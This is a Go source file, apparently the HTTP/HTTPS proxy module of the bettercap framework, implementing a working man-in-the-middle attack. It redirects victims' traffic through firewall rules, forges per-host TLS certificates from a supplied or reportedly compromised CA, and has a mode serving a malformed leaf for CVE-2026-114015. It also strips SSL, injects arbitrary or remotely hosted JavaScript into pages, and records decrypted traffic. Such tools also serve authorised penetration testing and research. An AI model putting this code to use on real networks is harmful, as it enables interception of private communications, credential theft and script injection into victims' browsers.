package http_proxy

import (
	"bufio"
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/tls"
	"crypto/x509"
	"fmt"
	"io/ioutil"
	"net"
	"net/http"
	"net/url"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/bettercap/bettercap/v2/firewall"
	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/session"
	btls "github.com/bettercap/bettercap/v2/tls"

	"github.com/elazarl/goproxy"
	"github.com/inconshreveable/go-vhost"

	"github.com/evilsocket/islazy/fs"
	"github.com/evilsocket/islazy/log"
	"github.com/evilsocket/islazy/str"
	"github.com/evilsocket/islazy/tui"

	"github.com/robertkrimen/otto"
)

const (
	httpReadTimeout  = 5 * time.Second
	httpWriteTimeout = 10 * time.Second
)

type HTTPProxy struct {
	Name        string
	Address     string
	Server      *http.Server
	Redirection *firewall.Redirection
	Proxy       *goproxy.ProxyHttpServer
	Script      *HttpProxyScript
	LeafBits    int
	Blacklist   []string
	Whitelist   []string
	// RedirectIface optionally overrides the interface traffic is redirected
	// from when redirect is enabled (empty means the session interface).
	RedirectIface string
	Sess          *session.Session
	Stripper      *SSLStripper
	PcapOutput    string

	connectAction atomic.Pointer[goproxy.ConnectAction]
	pcapWriter    atomic.Pointer[ProxyPCAP]
	jsHook        string
	isTLS         bool
	isRunning     bool
	doRedirect    bool
	sniListener   net.Listener
	tag           string
}

func stripPort(s string) string {
	ix := strings.IndexRune(s, ':')
	if ix == -1 {
		return s
	}
	return s[:ix]
}

type dummyLogger struct {
	p *HTTPProxy
}

func (l dummyLogger) Printf(format string, v ...interface{}) {
	msg := str.Trim(fmt.Sprintf(format, v...))

	// goproxy reports client side failures through its logger: surface the
	// relevant ones instead of hiding them in the debug output.
	if strings.Contains(msg, "Cannot handshake client") {
		switch {
		case strings.Contains(msg, "i/o timeout"):
			l.p.Warning("MITM connection timed out before the client sent a request: %s", msg)
		case strings.Contains(msg, "unknown certificate authority"),
			strings.Contains(msg, "bad certificate"),
			strings.Contains(msg, "handshake failure"),
			strings.Contains(msg, "protocol version"),
			strings.Contains(msg, "no supported versions"):
			l.p.Warning("MITM rejected by the client: %s", msg)
			l.p.Warning("the client does not trust the forged chain, or it performs CRL/OCSP or CT checks")
		default:
			l.p.Debug("[goproxy.log] %s", msg)
		}
		return
	}

	l.p.Debug("[goproxy.log] %s", msg)
}

// ResolveProxyRedirectAddress returns the bind/redirect address for a proxy.
// When a redirect interface is set, its IPv4 address replaces the default
// "<interface address>" value (and 0.0.0.0), so the proxy listens on the
// interface being redirected and DNAT can target a reachable local address.
func ResolveProxyRedirectAddress(sess *session.Session, addressParam, iface, address string) (string, error) {
	if iface == "" {
		return address, nil
	}

	found, raw := sess.Env.Get(addressParam)
	if address != "" && address != "0.0.0.0" && (!found || raw != session.ParamIfaceAddress) {
		return address, nil
	}

	ep, err := network.FindInterface(iface)
	if err != nil {
		return "", fmt.Errorf("could not resolve proxy redirect interface %q: %w", iface, err)
	}
	if ep == nil || ep.IpAddress == "" || ep.IpAddress == network.MonitorModeAddress {
		return "", fmt.Errorf("proxy redirect interface %q has no IPv4 address", iface)
	}

	return ep.IpAddress, nil
}

func NewHTTPProxy(s *session.Session, tag string) *HTTPProxy {
	p := &HTTPProxy{
		Name:       "http.proxy",
		Proxy:      goproxy.NewProxyHttpServer(),
		Sess:       s,
		Stripper:   NewSSLStripper(s, false),
		isTLS:      false,
		doRedirect: true,
		Server:     nil,
		Blacklist:  make([]string, 0),
		Whitelist:  make([]string, 0),
		tag:        session.AsTag(tag),
	}

	p.Proxy.Verbose = false
	p.Proxy.Logger = dummyLogger{p}

	p.Proxy.NonproxyHandler = http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		if p.doProxy(req) {
			if !p.isTLS {
				req.URL.Scheme = "http"
			}
			req.URL.Host = req.Host
			p.Proxy.ServeHTTP(w, req)
		}
	})

	p.connectAction.Store(goproxy.MitmConnect)
	p.Proxy.OnRequest().HandleConnectFunc(func(host string, ctx *goproxy.ProxyCtx) (*goproxy.ConnectAction, string) {
		return p.connectAction.Load(), host
	})
	p.Proxy.OnRequest().DoFunc(p.onRequestFilter)
	p.Proxy.OnRequest().DoFunc(p.onRequestCapture)
	p.Proxy.OnResponse().DoFunc(p.onResponseFilter)
	p.Proxy.OnResponse().DoFunc(p.onResponseCapture)

	return p
}

func (p *HTTPProxy) startPCAP() error {
	p.closePCAP()
	if p.PcapOutput == "" {
		return nil
	}

	writer, err := NewProxyPCAP(p.PcapOutput, p.Sess)
	if err != nil {
		return fmt.Errorf("could not open proxy pcap output %s: %w", p.PcapOutput, err)
	}
	p.pcapWriter.Store(writer)
	p.Info("saving decrypted HTTP traffic to %s", p.PcapOutput)
	return nil
}

func (p *HTTPProxy) closePCAP() {
	if writer := p.pcapWriter.Swap(nil); writer != nil {
		writer.Close()
	}
}

func (p *HTTPProxy) Debug(format string, args ...interface{}) {
	p.Sess.Events.Log(log.DEBUG, p.tag+format, args...)
}

func (p *HTTPProxy) Info(format string, args ...interface{}) {
	p.Sess.Events.Log(log.INFO, p.tag+format, args...)
}

func (p *HTTPProxy) Warning(format string, args ...interface{}) {
	p.Sess.Events.Log(log.WARNING, p.tag+format, args...)
}

func (p *HTTPProxy) Error(format string, args ...interface{}) {
	p.Sess.Events.Log(log.ERROR, p.tag+format, args...)
}

func (p *HTTPProxy) Fatal(format string, args ...interface{}) {
	p.Sess.Events.Log(log.FATAL, p.tag+format, args...)
}

func (p *HTTPProxy) doProxy(req *http.Request) bool {
	if req.Host == "" {
		p.Error("got request with empty host: %v", req)
		return false
	}

	hostname := strings.Split(req.Host, ":")[0]
	for _, local := range []string{"localhost", "127.0.0.1"} {
		if hostname == local {
			p.Error("got request with localed host: %s", req.Host)
			return false
		}
	}

	return true
}

func (p *HTTPProxy) shouldProxy(req *http.Request) bool {
	hostname := strings.Split(req.Host, ":")[0]

	// check for the whitelist
	for _, expr := range p.Whitelist {
		if matched, err := filepath.Match(expr, hostname); err != nil {
			p.Error("error while using proxy whitelist expression '%s': %v", expr, err)
		} else if matched {
			p.Debug("hostname '%s' matched whitelisted element '%s'", hostname, expr)
			return true
		}
	}

	// then the blacklist
	for _, expr := range p.Blacklist {
		if matched, err := filepath.Match(expr, hostname); err != nil {
			p.Error("error while using proxy blacklist expression '%s': %v", expr, err)
		} else if matched {
			p.Debug("hostname '%s' matched blacklisted element '%s'", hostname, expr)
			return false
		}
	}

	return true
}

func (p *HTTPProxy) Configure(address string, proxyPort int, httpPort int, doRedirect bool, scriptPath string,
	jsToInject string, stripSSL bool) error {
	var err error

	// check if another http(s) proxy is using sslstrip and merge strippers
	if stripSSL {
		for _, mname := range []string{"http.proxy", "https.proxy"} {
			err, m := p.Sess.Module(mname)
			if err == nil && m.Running() {
				var mextra interface{}
				var mstripper *SSLStripper
				mextra = m.Extra()
				mextramap := mextra.(map[string]interface{})
				mstripper = mextramap["stripper"].(*SSLStripper)
				if mstripper != nil && mstripper.Enabled() {
					p.Info("found another proxy using sslstrip -> merging strippers...")
					p.Stripper = mstripper
					break
				}
			}
		}
	}

	p.Stripper.Enable(stripSSL)
	p.Address = address
	p.doRedirect = doRedirect
	p.jsHook = ""

	if strings.HasPrefix(jsToInject, "http://") || strings.HasPrefix(jsToInject, "https://") {
		p.jsHook = fmt.Sprintf("<script src=\"%s\" type=\"text/javascript\"></script></head>", jsToInject)
	} else if fs.Exists(jsToInject) {
		if data, err := ioutil.ReadFile(jsToInject); err != nil {
			return err
		} else {
			jsToInject = string(data)
		}
	}

	if p.jsHook == "" && jsToInject != "" {
		if !strings.HasPrefix(jsToInject, "<script ") {
			jsToInject = fmt.Sprintf("<script type=\"text/javascript\">%s</script>", jsToInject)
		}
		p.jsHook = fmt.Sprintf("%s</head>", jsToInject)
	}

	if scriptPath != "" {
		if err, p.Script = LoadHttpProxyScript(scriptPath, p.Sess); err != nil {
			return err
		} else {
			p.Debug("proxy script %s loaded.", scriptPath)
		}
	}

	p.Server = &http.Server{
		Addr:         fmt.Sprintf("%s:%d", p.Address, proxyPort),
		Handler:      p.Proxy,
		ReadTimeout:  httpReadTimeout,
		WriteTimeout: httpWriteTimeout,
	}

	if err := p.startPCAP(); err != nil {
		return err
	}

	if p.doRedirect {
		if !p.Sess.Firewall.IsForwardingEnabled() {
			p.Info("enabling forwarding.")
			p.Sess.Firewall.EnableForwarding(true)
		}

		redirectIface := p.RedirectIface
		if redirectIface == "" {
			redirectIface = p.Sess.Interface.Name()
		}

		p.Redirection = firewall.NewRedirection(redirectIface,
			"TCP",
			httpPort,
			p.Address,
			proxyPort)
		if p.RedirectIface != "" {
			// Do not redirect traffic addressed to the proxy/redirect
			// interface itself (e.g. a rogue AP's captive portal).
			p.Redirection.ExcludeAddress = p.Address
		}

		if err := p.Sess.Firewall.EnableRedirection(p.Redirection, true); err != nil {
			p.closePCAP()
			return err
		}

		p.Debug("applied redirection %s", p.Redirection.String())
	} else {
		p.Warning("port redirection disabled, the proxy must be set manually to work")
	}

	p.Sess.UnkCmdCallback = func(cmd string) bool {
		if p.Script != nil {
			return p.Script.OnCommand(cmd)
		}
		return false
	}

	return nil
}

func (p *HTTPProxy) TLSConfigFromCA(ca *tls.Certificate) func(host string, ctx *goproxy.ProxyCtx) (*tls.Config, error) {
	_, caIsECDSA := ca.PrivateKey.(*ecdsa.PrivateKey)
	leafBits := p.LeafBits
	// A previous configuration may still have handshakes in flight.
	// Keep its certificates and its signer together for their entire lifetime.
	var certificates sync.Map

	return func(host string, ctx *goproxy.ProxyCtx) (c *tls.Config, err error) {
		parts := strings.SplitN(host, ":", 2)
		hostname := parts[0]
		port := 443
		if len(parts) > 1 {
			port, err = strconv.Atoi(parts[1])
			if err != nil {
				port = 443
			}
		}

		var cert *tls.Certificate
		cacheKey := fmt.Sprintf("%s:%d", hostname, port)
		if cached, ok := certificates.Load(cacheKey); ok {
			cert = cached.(*tls.Certificate)
			p.Debug("serving spoofed certificate for %s:%d", tui.Yellow(hostname), port)
		} else {
			p.Info("creating spoofed certificate for %s:%d", tui.Yellow(hostname), port)
			cert, err = btls.SignCertificateForHost(ca, hostname, port, leafBits)
			if err != nil {
				p.Warning("cannot sign host certificate with provided CA: %s", err)
				return nil, err
			}

			certificates.Store(cacheKey, cert)
		}

		config := tls.Config{
			InsecureSkipVerify: true,
			Certificates:       []tls.Certificate{*cert},
			// called as soon as the client sends its hello, before any
			// certificate is chosen
			GetConfigForClient: func(hello *tls.ClientHelloInfo) (*tls.Config, error) {
				p.logClientHello(hostname, port, hello, caIsECDSA)
				return nil, nil
			},
		}

		return &config, nil
	}
}

// TLSConfigForCVE2026114015 returns a goproxy TLS config callback that serves a
// CVE-2026-114015 malformed leaf followed by the real origin certificate chain.
func (p *HTTPProxy) TLSConfigForCVE2026114015(provider *btls.CVE2026114015Provider) func(host string, ctx *goproxy.ProxyCtx) (*tls.Config, error) {
	return func(host string, ctx *goproxy.ProxyCtx) (*tls.Config, error) {
		parts := strings.SplitN(host, ":", 2)
		hostname := parts[0]
		port := 443
		if len(parts) > 1 {
			if parsed, err := strconv.Atoi(parts[1]); err == nil {
				port = parsed
			}
		}
		cert, err := provider.CertificateForHost(hostname, port)
		if err != nil {
			p.Warning("cannot build CVE-2026-114015 certificate chain for %s:%d: %s", hostname, port, err)
			return nil, err
		}
		p.Debug("serving CVE-2026-114015 malformed leaf chain for %s:%d (%d origin certs)", hostname, port, len(cert.Certificate)-1)
		return &tls.Config{
			InsecureSkipVerify: true,
			MinVersion:         tls.VersionTLS12,
			Certificates:       []tls.Certificate{*cert},
			GetConfigForClient: func(hello *tls.ClientHelloInfo) (*tls.Config, error) {
				p.logClientHello(hostname, port, hello, false)
				return nil, nil
			},
		}, nil
	}
}

// logClientHello logs the capabilities advertised by the client so that a
// failed interception can be diagnosed: a client that does not offer an
// ECDSA P-384 signature algorithm can never accept a certificate signed by the
// compromised eMudhra CAs.
func (p *HTTPProxy) logClientHello(host string, port int, hello *tls.ClientHelloInfo, caIsECDSA bool) {
	schemes := make([]string, 0, len(hello.SignatureSchemes))
	hasP384 := false
	for _, scheme := range hello.SignatureSchemes {
		schemes = append(schemes, scheme.String())
		if scheme == tls.ECDSAWithP384AndSHA384 {
			hasP384 = true
		}
	}

	versions := make([]string, 0, len(hello.SupportedVersions))
	for _, version := range hello.SupportedVersions {
		versions = append(versions, tls.VersionName(version))
	}

	p.Debug("client hello from %s:%d: versions=[%s] sigalgs=[%s] curves=[%s] sni=%q",
		tui.Yellow(host), port,
		strings.Join(versions, " "),
		strings.Join(schemes, " "),
		strings.Join(curveNames(hello.SupportedCurves), " "),
		hello.ServerName)

	if caIsECDSA && !hasP384 {
		p.Warning("%s:%d does not offer ecdsa_secp384r1_sha384, it cannot accept the eMudhra chain", host, port)
	}
}

func curveNames(curves []tls.CurveID) []string {
	names := make([]string, 0, len(curves))
	for _, curve := range curves {
		names = append(names, curve.String())
	}
	return names
}

func (p *HTTPProxy) ConfigureTLS(address string, proxyPort int, httpPort int, doRedirect bool, scriptPath string,
	ca *tls.Certificate, jsToInject string, stripSSL bool, leafBits int) (err error) {
	if ca == nil || len(ca.Certificate) == 0 {
		return fmt.Errorf("no certificate authority configured")
	}

	if ca.Leaf == nil {
		if ca.Leaf, err = x509.ParseCertificate(ca.Certificate[0]); err != nil {
			return err
		}
	}

	if err = p.Configure(address, proxyPort, httpPort, doRedirect, scriptPath, jsToInject, stripSSL); err != nil {
		return err
	}

	p.LeafBits = leafBits
	p.isTLS = true
	p.Name = "https.proxy"
	p.connectAction.Store(&goproxy.ConnectAction{
		Action:    goproxy.ConnectMitm,
		TLSConfig: p.TLSConfigFromCA(ca),
	})

	return nil
}

// ConfigureTLSMalformedLeaf configures the proxy in CVE-2026-114015 mode:
// each intercepted host receives the malformed attacker leaf followed by the
// real origin's certificate chain. CA signing settings are not used.
func (p *HTTPProxy) ConfigureTLSMalformedLeaf(address string, proxyPort int, httpPort int, doRedirect bool,
	scriptPath string, jsToInject string, stripSSL bool) error {
	provider, err := btls.NewCVE2026114015Provider()
	if err != nil {
		return err
	}
	if err := p.Configure(address, proxyPort, httpPort, doRedirect, scriptPath, jsToInject, stripSSL); err != nil {
		return err
	}
	p.LeafBits = 0
	p.isTLS = true
	p.Name = "https.proxy"
	p.connectAction.Store(&goproxy.ConnectAction{
		Action:    goproxy.ConnectMitm,
		TLSConfig: p.TLSConfigForCVE2026114015(provider),
	})
	return nil
}

func (p *HTTPProxy) httpWorker() error {
	p.isRunning = true
	return p.Server.ListenAndServe()
}

type dumbResponseWriter struct {
	net.Conn
}

func (dumb dumbResponseWriter) Header() http.Header {
	panic("Header() should not be called on this ResponseWriter")
}

func (dumb dumbResponseWriter) Write(buf []byte) (int, error) {
	if bytes.Equal(buf, []byte("HTTP/1.0 200 OK\r\n\r\n")) {
		return len(buf), nil // throw away the HTTP OK response from the faux CONNECT request
	}
	return dumb.Conn.Write(buf)
}

func (dumb dumbResponseWriter) WriteHeader(code int) {
	panic("WriteHeader() should not be called on this ResponseWriter")
}

func (dumb dumbResponseWriter) Hijack() (net.Conn, *bufio.ReadWriter, error) {
	return dumb, bufio.NewReadWriter(bufio.NewReader(dumb), bufio.NewWriter(dumb)), nil
}

func (p *HTTPProxy) httpsWorker() error {
	var err error

	// listen to the TLS ClientHello but make it a CONNECT request instead
	p.sniListener, err = net.Listen("tcp", p.Server.Addr)
	if err != nil {
		return err
	}

	p.isRunning = true
	for p.isRunning {
		c, err := p.sniListener.Accept()
		if err != nil {
			p.Warning("error accepting connection: %s.", err)
			continue
		}

		go func(c net.Conn) {
			now := time.Now()
			c.SetReadDeadline(now.Add(httpReadTimeout))
			c.SetWriteDeadline(now.Add(httpWriteTimeout))

			tlsConn, err := vhost.TLS(c)
			if err != nil {
				p.Warning("error reading SNI: %s.", err)
				return
			}

			hostname := tlsConn.Host()
			if hostname == "" {
				p.Warning("client does not support SNI.")
				return
			}

			p.Debug("proxying connection from %s to %s", tui.Bold(stripPort(c.RemoteAddr().String())), tui.Yellow(hostname))

			req := &http.Request{
				Method: "CONNECT",
				URL: &url.URL{
					Opaque: hostname,
					Host:   net.JoinHostPort(hostname, "443"),
				},
				Host:       hostname,
				Header:     make(http.Header),
				RemoteAddr: c.RemoteAddr().String(),
			}
			p.Proxy.ServeHTTP(dumbResponseWriter{tlsConn}, req)
		}(c)
	}

	return nil
}

func (p *HTTPProxy) Start() {
	go func() {
		var err error

		strip := tui.Yellow("enabled")
		if !p.Stripper.Enabled() {
			strip = tui.Dim("disabled")
		}

		p.Info("started on %s (sslstrip %s)", p.Server.Addr, strip)

		if p.isTLS {
			err = p.httpsWorker()
		} else {
			err = p.httpWorker()
		}

		if err != nil && err.Error() != "http: Server closed" {
			p.Fatal("%s", err)
		}
	}()
}

func (p *HTTPProxy) Stop() error {
	defer p.closePCAP()

	if p.Script != nil {
		if p.Script.Plugin.HasFunc("onExit") {
			if _, err := p.Script.Call("onExit"); err != nil {
				log.Error("Error while executing onExit callback: %s", "\nTraceback:\n  "+err.(*otto.Error).String())
			}
		}
	}

	if p.doRedirect && p.Redirection != nil {
		p.Debug("disabling redirection %s", p.Redirection.String())
		if err := p.Sess.Firewall.EnableRedirection(p.Redirection, false); err != nil {
			return err
		}
		p.Redirection = nil
	}

	p.Sess.UnkCmdCallback = nil

	if p.isTLS {
		p.isRunning = false
		p.sniListener.Close()
		return nil
	} else {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		return p.Server.Shutdown(ctx)
	}
}
